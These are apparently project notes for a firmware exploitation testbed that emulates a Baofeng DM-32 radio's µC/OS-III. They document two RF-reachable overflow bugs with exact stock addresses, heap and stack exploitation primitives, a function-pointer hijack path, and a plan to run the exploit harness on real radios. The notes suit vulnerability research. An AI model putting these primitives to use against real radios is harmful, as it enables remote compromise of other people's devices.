  10215. The model returns ok-flag / ptr / NULL instead; the error PATHS are safe (NULL/0 on failure, matching
  the stock -- no partial-allocation-on-error), so the exact code value is cosmetic, not exploitation-relevant.
- **Default malloc alignment.** The public wrapper takes `align` from its caller (not a fixed constant);
  Pool_Alloc also takes `align`, so alignment BEHAVIOR is modeled, but no single "malloc default align" is pinned.
- **Descriptor fields +0x20/+0x24/+0x2c/+0x30.** Minor per-segment bookkeeping/user fields (one exposed by the
  POOL getter @0x306b444 as +0x24); modeled as reserved/zeroed, not consulted by the allocator's core paths.
- **ISR runs on the canonical uC/OS-III ISR stack.** The dispatcher switches SP to the TOP of
  **OSCfg_ISRStk** (computed at runtime: OSCfg_ISRStkBasePtr + OSCfg_ISRStkSize*4) -- i.e. the exact
  stack uC/OS-III defines and that the stock uses (its fixed 0x4b4f0 is the top of ITS OSCfg_ISRStk).
  There is no longer a separate hand-rolled ISR stack. gdb high-water under running ticks: **56 of 512
  bytes** used (456 spare). (Earlier the dispatcher used a private OS_CPU_ExceptStk alongside an unused
  OSCfg_ISRStk -- not truly 1:1; fixed so OSCfg_ISRStk is the one ISR stack, which also keeps the redzone
  check correct if OS_CFG_TASK_STK_REDZONE_EN is ever enabled.)
- **No dead/stale refs** after the ISR rework (comments + the unused OSIntNestingCtr extern cleaned).

<a id="doc-qemu-1to1-port-notes-md--final-allocator--stack-audit-2026-11-30--what-is-11-and-what-diverges"></a>
#### FINAL ALLOCATOR + STACK AUDIT (2026-11-30) — what is 1:1 and what diverges

HEAP allocator (segment bump) — now fully reversed and modeled 1:1, INCLUDING LOCKING:
- Family: need-calc @0x306abb8, bump core @0x306ac5c, public Mem_SegAlloc wrapper (~0x306aef0),
  stamp/init @0x306acac, rem-size/validate @0x306af84, seg-clear @0x306b048, seg-create @0x306b094.
- seg-create carves a new sub-segment OUT OF the default segment's bump pointer (reads default
  seg->cur @0x45200+0x3c, need-calcs, bumps) — sub-pools come from the same bump core. Confirmed.
- NO per-block free anywhere: the ONLY writers of cur(+0x3c)/free(+0x44) are bump (dec), stamp (init),
  seg-clear (zero), seg-create (new seg). No function returns an individual allocation. Confirmed by
  enumerating every +0x3c/+0x44 writer.
- LOCKING: the allocator runs inside a critical section. 0x1018c = CPU_SR_Save (mfcr psr; clear PSR
  bits 4 & 6; mtcr), 0x1019c = CPU_SR_Restore (mtcr psr), 0x1023c/0x10260 = CPU_IntDisMeasStart/Stop
  (nesting + timestamp -> the stock has CPU_CFG_INT_DIS_MEAS_EN ON), 0x101b4 = assert (spin).
  Model now: CPU_SR_Save matches 0x1018c byte-for-byte; Pool_Alloc/RemSizeGet/SegClr wrap their work
  in CPU_CRITICAL_ENTER/EXIT. (We leave INT_DIS_MEAS off — it only adds timing, not allocation effect.)
- Error codes (stock Mem_*): 10000 OK, 10001 null-seg, 10101 bad-size, 10110/10130/10131/10132 create
  args, 10120 bad-magic, 10210 OOM, 10211 size-overflow, 10215 no-default-seg.

STACK / ISR — now matched 1:1 to the stock model:
- The stock IRQ entry @0x1064c saves the SAME 68-byte frame as our port: `subi sp,68; stm r0-r13;
  st.w r15,(sp,0x38); mfcr cr2->(sp,0x3c); mfcr cr4->(sp,0x40)`. IDENTICAL. ✓
- The stock PIC EOI is `st.w 4,(0x17000010)` (COW1 bit2); our dispatcher does the same. ✓
- Task stacks are STATIC arrays (region ~0x2f000-0x42000, BELOW the heap seg [0x42a00,0x45200)); they
  are NOT bump-allocated. Our testbed uses static CPU_STK arrays -> matches.
- **MATCHED (was DIVERGENCE 1): dedicated ISR/exception stack.** OS_CPU_IntDispatch parks the
  interrupted SP in OS_CPU_IntSavedSP (stock scratch @0x18000bcc) and switches SP to the TOP of the
  canonical uC/OS-III ISR stack OSCfg_ISRStk (OSCfg_ISRStkBasePtr + OSCfg_ISRStkSize*4; the stock's
  fixed 0x4b4f0 is the top of ITS OSCfg_ISRStk) for the ISR body, exactly like the stock.
- **MATCHED (was DIVERGENCE 2): common dispatcher + software vector table.** The VBR routes every PIC
  vector (32..63) to ONE prologue OS_CPU_IntDispatch (stock @0x1064a), which computes source =
  PSR_VEC-32 and calls `OS_CPU_ISR_Table[source](source)` (stock table @0x4524c). OSIntExit->OSIntCtxSw
  updates OS_CPU_IntSavedSP and RETURNS to the dispatcher, whose epilogue restores + rte's.

IMPLEMENTED + FIXED (2026-11-30): the rework first HUNG the tick. Root cause: the new OSIntCtxSw
returns via `rts`, but its `jbsr OSTaskSwHook` clobbers r15 (its own return address) -> `rts` looped
back into OSIntCtxSw (PC spinning at 0x30019fa, SP parked 8 bytes into the ISR stack). Fix: push/pop
r15 around the body. (OS_CPU_TrapHandler and the dispatcher end in `rte`, not `rts`, so they are
immune to this.) After the fix: ping-pong + preemptive tick + OSTimeDly all pass through the common
dispatcher. NOTE (still true): these two items are interrupt PLUMBING; they don't change what a
stack/heap exploit targets (the 68-byte frame + task stack, already identical), so fidelity here is
architectural completeness rather than new exploitation surface.

<a id="doc-qemu-1to1-port-notes-md--heap-handlers--instruction-level-verification-every-byte-checked-2026-11-30"></a>
#### Heap handlers — instruction-level verification (every byte checked, 2026-11-30)
Verified each stock routine instruction-by-instruction and made the model match:
- **bump core @0x0306ac5c** — `rem=cur%align; pad=rem?align-rem:0; need=pad+size;` then, IN ORDER:
  `free>=need` (0x306ac7a), `need>=pad` (0x306ac7e), `need>=size` (0x306ac82), `cur+need>=cur`
  (0x306ac8a) — all UNSIGNED (cmphs/bf) wrap guards; commit `cur+=need; free-=need;` return `cur+pad`.
  Model `Pool_Alloc` now replicates all four guards in that order (earlier model had only `free<need`).
- **need-calc @0x0306abb8** — general (count,size,align); for count==1 reduces to `pad_cur+size`,
  matching the bump core. (Used by the public wrapper as a pre-check.)
- **public wrapper (Mem_SegAlloc)** — lock(0x1018c) → snapshot free/cur → need-calc(0x306abb8) →
  `free>=need` → bump(0x306ac5c) → unlock(0x10260). Error codes: 10211 (size overflow), 10210 (OOM),
  10000 (OK). Modeled via the `p_ok`/magic path.
- **stamp/init @0x0306acac** — PCB@0x45200: magic=HEAP, +4=self, zero bookkeeping, base=cur=0x42a00,
  size=free=0x2800; `[0x429fc]=0x45200` (global default-seg ptr). Descriptor offsets compile-asserted.
- **seg-clear @0x0306b048** — magic->NONE (0x454e4f4e), bookkeeping/base/cur/size/free zeroed. The only "free".

<a id="doc-qemu-1to1-port-notes-md--heap-exploitability-verdict-honest-corrected"></a>
#### Heap exploitability verdict (honest, corrected)
No inline per-block metadata, no free list -> **no glibc/dlmalloc unlink or metadata write-what-where,
no per-block free (no UAF/double-free)**. The reachable, layout-dependent avenues (all modeled in the
testbed now) are: (1) mid-region overflow -> adjacent object's DATA in the same segment; (2) cross-segment
overflow -> the next sequentially-carved child region; (3) top-of-segment overflow -> the PCB (cur/free,
immediately after the region) -> redirect the next alloc; (4) an overflow that lands on a segment
descriptor -> next/prev splice on SegClr = write-what-where (descriptors live in control storage, so only
if one is adjacent to the overflow). None is a generic allocator primitive. A mid-heap overflow clobbers
the ADJACENT object's DATA (layout-dependent). **CORRECTION to an earlier note:** the default segment's PCB is NOT in an
unreachable region — it sits **immediately after its managed region** (region [0x42a00,0x45200),
PCB @0x45200; a ptr to it at 0x429fc just below). So an overflow from the TOP-MOST allocation that runs
past the region end reaches the PCB and can corrupt `cur`(+0x3c)/`free`(+0x44)/`magic`; overwriting
`cur` redirects the NEXT allocation to an attacker-chosen address (a CONDITIONAL write primitive, needs
the overflowing buffer at/near the heap top — not generic). The testbed now reproduces this adjacency
(`region_end == &PCB`). NET: the strong primitives remain the STACK overflows (bug#1/#2); the heap's
only metadata avenue is this conditional top-of-heap→PCB overwrite. (An even-earlier model fabricated a
free-list UNLINK; removed — the stock has none.)

<a id="doc-qemu-1to1-port-notes-md--os_tcb-layout-fidelity-measured-2026-11-29-os_cfg_dbg_en1"></a>
#### OS_TCB layout fidelity (measured 2026-11-29, OS_CFG_DBG_EN=1)
- `sizeof(OS_TCB)=0xC4`; **`StkPtr`@0x00** — MATCHES the stock (0x00). This is the exploit-critical
  field (the ctx-switch loads it; stack-pivot/overflow targets it), so the key invariant holds.
- `NamePtr`@**0x0C** in the pinned open-source uC/OS-III (commit 9a3fc5f4) vs the stock's **0x34**.
  This is a uC/OS-III version / field-ordering difference (the stock moves StkLimit/StkBase/StkSize
  etc. ahead of NamePtr), NOT a config toggle. Not faked: for byte-exact TCB offsets beyond StkPtr,
  the stock image itself remains the reference. StkPtr (offset 0) is the one that matters for exploits.


---

<a id="doc-qemu-1to1-port-to-hardware-md"></a>
## QEMU_1to1/PORT_TO_HARDWARE.md

<a id="doc-qemu-1to1-port-to-hardware-md--porting-the-µcos-iii-exploit-harness-to-the-real-dm-32-radio"></a>
### Porting the µC/OS-III exploit harness to the real DM-32 radio

Goal (user's words): run the Open25 exploit bits on the stock radio's **native µC/OS-III**, on real
hardware, **with the same debug facilities we use now**, so the exploit can be tooled in an environment
close to the silicon rather than only in QEMU `-M dm32`.

> **SAFETY — attended only.** Flashing and running on the radio are physical/RF actions. Nothing in this
> file is to be executed unattended. Keying a transmitter is gated behind a build flag and must stay off
> during exploit development. Have the recovery path (below) ready *before* the first flash.

---

<a id="doc-qemu-1to1-port-to-hardware-md--1-what-already-matches-the-real-radio-verified-in-qemu--from-the-re"></a>
#### 1. What already matches the real radio (verified in QEMU / from the RE)

The harness was built against the reversed stock, so most of the image is already radio-shaped:

| Area | Status | Evidence |
|------|--------|----------|
| CPU / ABI | ✅ CK803S, ABIv2, little-endian | `-mcpu=ck803`; context frame reversed from stock |
| **Flash boot header** | ✅ **byte-identical** | `app.bin[0..12]` = `DH_FLAG 0x0c646874`, entry `0x03001000`, magic `0x0f647874` — the stock boot contract (PORT_NOTES §boot) |
| XIP layout | ✅ `.text`/`.rodata` @`0x03001000`, `.data` LMA→IRAM VMA | `bsp/dm32.ld` |
| Vector table / VBR | ✅ VBR set in `startup.S` (cr1); fault vectors → spin = the stock `br .` lockup | PORT_NOTES §fault |
| Context switch | ✅ `OSCtxSw` as a plain function (no `trap`), 68-byte frame, `rte` via EPC/EPSR | reversed from stock `0x300225c` |
| Allocator model | ✅ segment bump (POOL/HEAP/NONE magics, offsets compile-asserted) | `src/heap/pool_heap.*` |
| **bug#1** (APRS) | ✅ `addAprsRecord` 80-byte sink, uncapped copy | `src/dmr/aprs.c` (stock `0x3061fdc`) |
| **bug#2** (DMR reasm) | ✅ uncapped counter @+0x384, 810-byte self-hijack | `src/dmr/reasm.c` (stock `0x3bfd4`) |
| Crash oracle | ✅ fault → EPC capture → faithful spin | `bsp/fault.S` + `BSP_FaultReport` |
| **Debug facilities** | ✅ request-driven serial command channel | `src/dmr/dbglink.c` — the µC/OS re-homing of Open25's `debuglink_cmd_playground` (`0x03037e40`) |

So the *exploit-relevant* firmware and the *debug tooling* are done and run today in QEMU. The port to
hardware is almost entirely **BSP peripheral bring-up**, which QEMU `-M dm32` stubs out.

<a id="doc-qemu-1to1-port-to-hardware-md--re-finding-2026-11-30-boot-sequence-clockpll-and-the-modem-api--reversed-from-the-binary"></a>
##### RE finding (2026-11-30): boot sequence, clock/PLL, and the modem API — reversed from the binary
Disassembly of the stock SPI-flash image `GD25080ETIG.BIN` (maps at XIP `0x03000000`, header byte-identical
to our image):
- **`_start` @`0x03001000`** sets PSR(cr0)/SP/VBR(cr1), copies `.data` flash→IRAM, zeros `.bss`, then calls
  `main`. **No clock/flash code here** — our `startup.S` already matches this 1:1. The boot ROM sets up SPI
  XIP (needed to fetch `_start` at all) and a base clock before this runs, and our image (same DH_FLAG
  entry) inherits that, exactly as the stock does.

**Correction to an earlier draft:** the firmware **does** program the PLL — just not in `_start`. The clock
init is a copied-to-IRAM routine at **VMA `0x12480` (flash `0x30043c8`)**. It escaped the first scan because
it builds the base with a shift, not a literal: `movi r3,0x88; lsli r3,r3,21` → **`r3 = 0x11000000`**.
Reversed register sequence against the clock manager @`0x11000000` (the `st.w` writes decode cleanly):

| write | meaning |
|-------|---------|
| `+0x30 = 4` | clock-source/divider select |
| `+0x10 = (read & 0xFF000000) \| maskA` | PLL config (maskA needs a clean decode) |
| `+0x24 \|= bit1` (bseti), `+0x28 = …` | enable / ratio |
| `+0x04 = config`, then **busy-wait bit30 = PLL lock**, then clear bits 2,3 | PLL enable + lock wait |
| `+0x2c = 0xFFFFFFFF` | clock-gate enable-all |
| `+0x3c &= ~0x3` | final gating |

This is reversed to register level; the two read-modify **masks (`+0x10`, `+0x04` config)** still need a
clean (Ghidra) decode before they can be trusted, so the sequence is **documented, not guessed into code**
(a wrong PLL value can't be validated here and could misclock the part). Serial-driven tooling runs fine on
the boot-ROM clock without it (the stock runs that way until `0x12480` executes); full-speed/RF timing needs
it. This supersedes the earlier "clock/PLL is boot-ROM-only / not a factor" note.

<a id="doc-qemu-1to1-port-to-hardware-md--modem-api-reversed--what-the-rxtx-shims-map-to-on-hardware"></a>
##### Modem API (reversed — what the RX/TX shims map to on hardware)
HR-C7000 modem/sysreg base **`0x11000000`**; DMR Layer-2 slot block **@+0x400** (map verified against the
`HR_C7000-DM32.svd` and the QEMU `dm32_sysreg` model):

- **TX** — `BSP_ModemTxKey()` (bsp.c, `#ifdef HW`, armed only by `HW_TX_ENABLE`) writes **`LAYER2_TXRX_CTRL`
  (`0x11000408`) = `0x40`** (TX-originate), exactly as the stock does once a slot is established
  (`LAYER2_CONTROL +0x400` bit1 `tx_master`, `LAYER2_SLOTON +0x404` bit0 0→1, 30 ms slot machine, IRQ on
  **PIC source 30**, stock ISR **@0x2c42c** reads `STATUS +0x41c` and clears via the INTERP bit). `tx_shim.c`
  calls it on the HW build. The full originate setup belongs in the modem-driver port; the key itself is done.
- **RX** — decoded frames arrive on the modem interrupt (**PIC source 30**) and are handed to the same sinks
  the bugs live in. The decode **producers** are located: **APRS** in `0x305c000–0x305e400` (the suspected
  text decoder `0x0305e10c`) writes the staging struct **`0x3ed78`** (len@0, data@`0x3ed7a`) that
  `addAprsRecord` consumes at `0x3062e88` (gated by `[0x3e08c+0x11]`); **DMR LC fragments** are fed to the
  reassembler struct **`0x3bfd4`** from `0x301e000–0x301f000`. The remaining RX item is the exact OS
  primitive (sem/queue) between the modem ISR and the decode task — `RxShim_Pend()`'s real backing — findable
  by disassembling that task; the sinks and the trigger are already pinned down.

---

<a id="doc-qemu-1to1-port-to-hardware-md--2-what-must-change-for-real-hardware-the-bsp"></a>
#### 2. What must change for real hardware (the BSP)

Replace the QEMU-tuned `bsp/bsp.c` + `bsp/startup.S` peripheral assumptions with the radio's real init.
Everything in `src/` (parsers, bugs, shims, dbglink) stays **unchanged**.

1. **Clock / PLL init** — ✅ **resolved (not needed).** Boot-ROM-provided; the stock firmware does not
   program it (see RE finding above). `startup.S` is unchanged.
2. **Flash controller / XIP** — ✅ **resolved (not needed).** Boot-ROM-provided; the DH_FLAG header makes
   the boot ROM set up XIP and jump to `0x03001000`. Runtime *codeplug* flash I/O (the `0x04000000` SSI
   driver) is a separate, later concern only if the exploit needs to touch stored config.
3. **UART0 @ `0x14030000`** — ✅ **implemented** in `BSP_HwInit()`: DLAB baud program (DLL/DLH), 8N1,
   FIFO on. Our firmware owns the baud (`BSP_BAUD` = 115200, `BSP_PCLK_HZ` = 84 MHz → divisor 46); the
   host matches with `python3 host/dbglink.py --baud 115200`. If the real UART PCLK differs from 84 MHz,
   adjust `BSP_PCLK_HZ` alone (confirm by scope or by reading the DLL/DLH latch over the debuglink).
4. **GPIO power-hold** — ✅ **implemented** in `BSP_HwInit()`: replicates the observed stock boot (bank-B
   bits 0/1 → output, driven low) and **leaves recovery pins 43/51 as inputs**. ⚠️ the active-low polarity
   is not yet confirmed on silicon — verify before the first flash (wrong polarity could drop power).
5. **RF modem (HR-C7000 / FD6818) behind the shims** — 🟡 **RE'd; TX implemented, RX path identified.** TX
   key is **implemented**: `TxShim_KeyTx()` → `BSP_ModemTxKey()` writes `LAYER2_TXRX_CTRL` (`0x11000408`) =
   `0x40`, armed only by `HW_TX_ENABLE` (see §4 and the Modem API section). **RX path reversed:** the DMR data
   task is **`"task cds"`** (entry `0x0300e49c`, TCB `0x3a298`, created at `0x0301d1d8`); it takes decoded
   frames from the **HR-C7000 RXBUF MMIO `0x160004b0`** (reader near `0x0300d46c`), on the **modem interrupt
   (PIC source 30)**, and dispatches DMR → burst dispatcher `0x0302819c` → `0x03027c18` → reassembler
   `0x03024fd8`, and APRS → classify `0x03062e88` → `addAprsRecord`. **Blocking primitive confirmed dynamically**
   (booted the stock on `-M dm32`, read the live OS object): the cds task **blocks on `OSFlagPend`** against an
   event-flag group named **`"event"`** at `0x3a270` (live type magic `"FLAG"`); the modem RX path
   `OSFlagPost`s it when a frame is in the RXBUF. So on hardware **`RxShim_Pend()` = `OSFlagPend` on the
   `"event"` group** and the modem driver posts it (the testbed `OS_SEM` ring is the equivalent blocking wait).
   For development you do **not** need RF at all: the `dbglink` `INJECT_APRS`/`INJECT_DMR` commands feed the
   real parsers over serial.
6. **Display / keypad** — ⬜ optional for exploit work; stub or port last.

Structure: a single `bsp.c` / `startup.S` serves both targets; the hardware-only init is `BSP_HwInit()`
under `#ifdef HW`, enabled by `make HW=1`. The QEMU regression (`make run` / `make run-dbglink`) keeps
using the default BSP, so nothing hardware-specific can break it.

---

<a id="doc-qemu-1to1-port-to-hardware-md--3-debug-facilities-over-the-real-link-no-code-change"></a>
#### 3. Debug facilities over the real link (no code change)

`host/dbglink.py` already speaks the full-duplex `A5 5A`/`5A A5` protocol over a socket. On hardware the
firmware side is identical; only the host transport changes — point the driver at the digirig serial
device instead of the QEMU TCP port:

```sh
# QEMU today:
python3 host/dbglink.py --port 7420 exploit
# real radio (after a pyserial shim, ~10 lines: swap socket for serial.Serial('/dev/tty.usbserial', 115200)):
python3 host/dbglink.py --dev /dev/tty.usbserial-XXXX exploit
```

This is exactly "the same debug facilities we use now" — `PEEK`/`POKE`/`INJECT_*`/`READ_CRASH`/
`REASM_STATE`/`REASM_ARBWRITE` — now against the µC/OS silicon.

---

<a id="doc-qemu-1to1-port-to-hardware-md--4-tx-safety-gate"></a>
#### 4. TX safety gate

`tx_shim.c` must, on the hardware build, wrap the real key behind `#ifdef HW_TX_ENABLE` (default OFF).
Exploit development runs with it OFF: a triggered "TX" is captured/counted, never emitted. Only an
attended, deliberately-enabled build keys the radio, on a dummy load / in a shielded setup.

---

<a id="doc-qemu-1to1-port-to-hardware-md--5-flash--recovery-procedure-attended"></a>
#### 5. Flash + recovery procedure (attended)

1. **Back up** the current stock firmware first (full flash read via the stock CPS / SWD if available).
2. Build the hardware image: `make HW=1 app.bin` (carries the DH_FLAG header already).
3. Flash via the known-good path (the same flasher used for the RadioFoundry/Open25 image, or SWD).
4. **Recovery:** boot-mode input pins 43/51 (bank B bits 11/19) select recovery at the boot ROM
   (`0x030017d0`). Confirm the recovery key-combo / pin state that forces the bootloader **before**
   flashing, so a bad image is recoverable without opening the radio.
5. First boot: connect `host/dbglink.py --dev /dev/tty.usbserial-XXXX --baud 115200` and send `ping`;
   expect `UCOS-DBG1` (if the serial is garbled, the UART PCLK ≠ 84 MHz — adjust `BSP_PCLK_HZ`). Then `peek` known globals
   and diff against QEMU to confirm the static memory image matches (the same cross-check `emu/open25_boot.py`
   does for the Open25 build).

---

<a id="doc-qemu-1to1-port-to-hardware-md--6-open-items-honest-status"></a>
#### 6. Open items (honest status)

- **Clock/PLL init** — reversed to register level (firmware routine @`0x12480`, base `0x11000000`); the two
  config masks (`+0x10`, `+0x04`) need a clean Ghidra decode before coding it. Documented, not guessed (§1).
  Not needed for serial-driven tooling (boot-ROM clock suffices); needed for full-speed/RF timing.
- **Flash-XIP** — boot-ROM-provided (the `0x04000000` SSI writes are all the runtime codeplug driver, not XIP
  setup); not a blocker.
- **GPIO power-hold polarity unconfirmed** — `BSP_HwInit()` replicates the observed boot (drive bank-B
  bits 0/1 low), but whether that is the power-hold and its polarity is not silicon-verified. **Verify
  before the first flash** — this is now the main risk at power-on.
- **UART PCLK assumed 84 MHz** — the baud divisor (46) assumes the UART clock equals the timer APB. If
  the first-boot serial is garbled, this is why; adjust `BSP_PCLK_HZ`.
- **Modem glue** — TX key done (`BSP_ModemTxKey`, HW_TX_ENABLE-gated); RX producers + IRQ-30 trigger RE'd;
  remaining: the OS primitive backing `RxShim_Pend()`, and the PLL masks above. Not needed for serial-driven
  (`dbglink` INJECT) tooling.
- **Flash packaging beyond the DH_FLAG header** (if the stock bootloader also checks a CRC/signature) is
  unconfirmed — verify against the bootloader before trusting the flash step.
- Display/keypad unported (cosmetic for this work).

<a id="doc-qemu-1to1-port-to-hardware-md--net-the-modembootclock-paths-are-now-reversed-from-the-binary-not-guessed-a-first-hardware-boot"></a>
##### Net: the modem/boot/clock paths are now reversed from the binary, not guessed. A first hardware boot
<a id="doc-qemu-1to1-port-to-hardware-md--for-serial-driven-tooling-is-gated-on-attended-checks-only--gpio-power-hold-polarity--the-flash"></a>
##### for **serial-driven tooling** is gated on attended checks only — GPIO power-hold polarity + the flash
<a id="doc-qemu-1to1-port-to-hardware-md--signature-check--and-runs-on-the-boot-rom-clock-full-speedrf-additionally-needs-the-two-pll"></a>
##### signature check — and runs on the boot-ROM clock. **Full-speed/RF** additionally needs the two PLL
<a id="doc-qemu-1to1-port-to-hardware-md--config-masks-decoded-1-and-the-rx-os-primitive-wired-the-tx-key-is-already-done"></a>
##### config masks decoded (§1) and the RX OS-primitive wired; the TX key is already done.


---

<a id="doc-qemu-1to1-readme-md"></a>
## QEMU_1to1/README.md

<a id="doc-qemu-1to1-readme-md--µcos-iii-ck803s-exploitation-testbed"></a>
### µC/OS-III CK803S exploitation testbed

A **µC/OS-III** base on the **C-SKY CK803S**, running under `qemu-system-cskyv2 -M dm32`, built to be as
close as possible to the stock **Baofeng DM-32** (DM32.01.01.032 / DP570UV) firmware for authorized
memory-corruption / exploitation research on the owner's own equipment.

**Why µC/OS-III (not the FreeRTOS Open25 playground):** the stock radio runs **Micrium µC/OS-III**. Matching the
RTOS gives faithful **task-stack geometry, OS_TCB layout, context-switch frame, register use, and allocation
behavior** — the things an exploit depends on. Fidelity goals (tracked in `PORT_NOTES.md`):
- Context-switch frame reversed 1:1 from the stock radio (68-byte frame: `r0-r13`@0, `r15`@0x38, `PSR`@0x3C, `PC`@0x40; `EPSR=cr2`, `EPC=cr4`).
- OS_TCB layout: **`StkPtr`@0x00 matches the stock** (the exploit-critical field). `NamePtr` lands at
  0x0C in the pinned open-source uC/OS-III vs the stock's 0x34 (a version/field-order difference, not
  faked — see `PORT_NOTES.md`). For byte-exact offsets past StkPtr, the stock image is the reference.
- Heap/allocator: the stock uses a **segment-based BUMP allocator** (uC/LIB `Mem_Seg` design; magics
  POOL/HEAP/NONE tag the segment descriptor), NOT a free-list `Mem_Pool`/BadAlloc heap. The testbed models
  it 1:1 (reversed descriptor offsets, bump alloc, no inline headers, no per-block free). Honest
  consequence: no glibc-style unlink primitive exists here -- see the exploitability verdict in `PORT_NOTES.md`.
- C-SKY ABIv2 register conventions (r0-r3 args, r4-r11 callee-saved, r14=sp, r15=lr).

NOT a goal: matching the stock's exact app addresses (the task set/sizes are ours). For byte-exact stock
addresses, use the stock image itself.

<a id="doc-qemu-1to1-readme-md--build--run"></a>
#### Build & run
```sh
vendor/fetch.sh          # clone the pinned Apache-2.0 Micrium sources (once)
make run                 # build the flash image and boot it in QEMU (-M dm32)
```
Toolchain: `csky-elf-gcc` (`-mcpu=ck803`). QEMU: the dm32uv-qemu build of `qemu-system-cskyv2`.

<a id="doc-qemu-1to1-readme-md--layout"></a>
#### Layout
- `bsp/`      startup (flash boot: DH_FLAG header + entry word), linker script, board init (UART/timer/PIC).
- `src/port/` the C-SKY µC/OS-III port (`os_cpu_*`) + uC-CPU C-SKY layer.
- `src/`      app + configs (`os_cfg*.h`, `cpu_cfg.h`, `lib_cfg.h`), test cases.
- `vendor/`   Apache-2.0 Micrium sources (fetched by `fetch.sh`, not committed).

<a id="doc-qemu-1to1-readme-md--license"></a>
#### License
Our code: see repo. Vendored Micrium sources are Apache-2.0 (see their own NOTICE/LICENSE after `fetch.sh`).


---

<a id="doc-qemu-1to1-qemu-patches-readme-md"></a>
## QEMU_1to1/qemu_patches/README.md

<a id="doc-qemu-1to1-qemu-patches-readme-md--qemu-accuracy-fix-access-error-fault-on-unassigned-access"></a>
### QEMU accuracy fix: access-error fault on unassigned access

The dm32 QEMU board (`dm32uv-qemu-work/qemu`, a local clone of upstream) models addresses that no
region covers with a background `dm32.unassigned` region that returns `MEMTX_DECODE_ERROR`. But the
CSKY target had **no `do_transaction_failed` hook**, so that error was silently dropped: a wild
instruction fetch (e.g. a corrupted return address from a stack smash) did **not** fault, so the
firmware's fault vector was never reached and the crash-capture oracle never fired.

Real CK803 raises the **access-error exception (`EXCP_CSKY_DATA_ABORT`, vector 2)** on an access to an
unmapped address, vectored through VBR. This fix makes QEMU do the same.

<a id="doc-qemu-1to1-qemu-patches-readme-md--the-change-my-part-of-the-committed-diff-0001-dm32-access-fault-on-unassignedpatch"></a>
#### The change (my part of the committed diff `0001-dm32-access-fault-on-unassigned.patch`)
Three hunks in the CSKY target (the committed patch also carries the pre-existing local dm32/csky
work for those files; these are the lines this fix adds):

- `target/csky/helper.c` — implement the hook:
  ```c
  G_NORETURN void csky_cpu_do_transaction_failed(CPUState *cs, hwaddr physaddr,
          vaddr addr, unsigned size, MMUAccessType access_type,
          int mmu_idx, MemTxAttrs attrs, MemTxResult response, uintptr_t retaddr)
  {
      CPUCSKYState *env = cpu_env(cs);
      cpu_restore_state(cs, retaddr);
      if (access_type == MMU_INST_FETCH) {
          env->pc = addr;        /* EPC = the faulting fetch addr (e.g. corrupted r15) */
      }
      helper_exception(env, EXCP_CSKY_DATA_ABORT);   /* vec 2, vectored through VBR */
      g_assert_not_reached();
  }
  ```
- `target/csky/cpu.h` — declaration next to `csky_cpu_do_unaligned_access`.
- `target/csky/cpu.c` — wire it into `csky_tcg_ops`: `.do_transaction_failed = csky_cpu_do_transaction_failed,`

<a id="doc-qemu-1to1-qemu-patches-readme-md--why-it-is-accurate"></a>
#### Why it is accurate
`csky_cpu_tlb_fill` maps every page `PAGE_EXEC` (nommu), so a wild fetch reaches the MMIO unassigned
region's read, which returns `DECODE_ERROR`; `do_transaction_failed` is called (cputlb.c) with
`MMU_INST_FETCH`, and we raise the access-error exception with `EPC` = the faulting fetch address.
Data loads/stores to unmapped addresses now fault too (was silently returning 0 / dropping the error).

<a id="doc-qemu-1to1-qemu-patches-readme-md--rebuild"></a>
#### Rebuild
```sh
cd dm32uv-qemu-work/qemu/build && ninja qemu-system-cskyv2
```

<a id="doc-qemu-1to1-qemu-patches-readme-md--verified"></a>
#### Verified
A ramp overflow (record[i]=i) of `addAprsRecord` now vectors to the fault handler and the oracle prints
`vec=0x2 (access error)`, `EPC=` the ramp bytes at the saved-r15 offset (`0x5b5a5958` originally; now
`0x63626160` since the record-array fidelity model grew `addAprsRecord`'s frame → buffer→r15 = 96 in the
testbed, vs 116 on the stock). Committed in the qemu clone as `d91ec46`.


---

<a id="doc-qemu-1to1-src-dmr-readme-md"></a>
## QEMU_1to1/src/dmr/README.md

<a id="doc-qemu-1to1-src-dmr-readme-md--dm-32-exploit-harness-on-µcos-iii"></a>
### DM-32 exploit harness on µC/OS-III

An Open25-style DMR/APRS exploit harness re-homed on the stock radio's **native µC/OS-III** (the CK803S
testbed), so bug#1 (APRS) and bug#2 (DMR frame reassembly) can be developed and tooled in an environment
that matches the real firmware's RTOS, context frame, stack geometry, allocator, and fault behavior —
rather than the FreeRTOS Open25 playground.

<a id="doc-qemu-1to1-src-dmr-readme-md--architecture--the-rf-boundary-is-the-only-shim"></a>
#### Architecture — the RF boundary is the only shim

```
   (attacker / test)                     (real radio: the modem driver)
   RxShim_Inject() ----\                         RF -> HR-C7000 -> decode
                        v                                 |
                   [ RX shim ]  <==== swap here ====>  [ modem RX driver ]
                        |  OS_SEM
                        v
                  cds data task  (cds_task.c)   <-- same task, same dispatch, on both
                   /          \
              RX_APRS        RX_DMR_LC
                 |               |
          aprs.c (bug#1)   reasm.c (bug#2)
          addAprsRecord    uncapped counter
                 \               /
                  hmem.c (the one byte memcpy == stock 0x2b338)
                        |
                  [ TX shim ]  <==== swap here ====>  [ modem TX driver ]
                   TxShim_KeyTx() (captured)                 real TX key
```

Everything between the two shims — the `cds` task, the parsers, the copy primitive, the bug — is
**identical** to what would run on the radio. The parser code cannot tell it is in QEMU. A real-radio
port replaces only `rx_shim.c` / `tx_shim.c` with the modem driver glue.

<a id="doc-qemu-1to1-src-dmr-readme-md--files"></a>
#### Files
- `rx_shim.{c,h}` — inject decoded frames; `cds` pends on an OS_SEM. (= the modem RX path)
- `tx_shim.{c,h}` — capture transmit attempts / TX keys. (= the modem TX path)
- `hmem.{c,h}`   — the single byte memcpy (no null-stop, no bound), faithful to stock `0x2b338`.
- `aprs.{c,h}`   — **bug#1**: staging `{u16 len@0, data@+2}` (stock `0x3ed78`/`0x3ed7a`), the
  clamp-free classifier (enable-flag gate), and `addAprsRecord` (80-byte stack sink, saved r15 above it).
- `reasm.{c,h}`  — **bug#2**: struct with `buffer@+90`, uncapped `counter@+0x384`, `max@+0x38a` at the
  exact stock offsets (compile-asserted); accumulation + direct-offset OOB paths; 810-byte self-hijack.
- `cds_task.{c,h}` — the `cds` data task: pend on RX, dispatch APRS→bug#1 / DMR-LC→bug#2.
- `defcb.{c,h}` — the deferred-callback sink (fn-ptr `@0x3e174`, drained by the event-flag task
  `@0x03054b7c` via `0x03032aa0`); bug#2's arbitrary write overwrites the fn-ptr → control-flow hijack
  from a pure memory write, no overflow.
